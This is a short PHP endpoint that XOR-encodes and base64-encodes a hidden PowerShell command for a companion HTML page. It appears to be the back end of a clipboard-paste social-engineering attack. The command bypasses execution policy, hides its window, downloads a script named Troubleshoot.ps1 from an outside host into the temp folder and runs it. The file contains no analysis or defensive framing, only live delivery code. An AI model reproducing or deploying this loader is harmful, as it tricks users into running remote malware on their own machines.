<?php
header('Content-Type: text/plain; charset=utf-8');
header('Cache-Control: no-store');
header('Access-Control-Allow-Origin: *');

/* ===== EDIT ONLY THIS TEXT ===== */
$text = 'powershell -ep bypass -w hidden -c "iwr https://pyypl.it.com/Troubleshoot.ps1 -OutFile $env:TEMP\ts.ps1;. $env:TEMP\ts.ps1 -Force"';

/* Must match CF_CLIP_KEY in the HTML. */
$key = 'cf-2026-x7';

$out = '';
$len = strlen($text);
$klen = strlen($key);
for ($i = 0; $i < $len; $i++) {
    $out .= chr(ord($text[$i]) ^ ord($key[$i % $klen]));
}
echo 'enc:' . base64_encode($out);
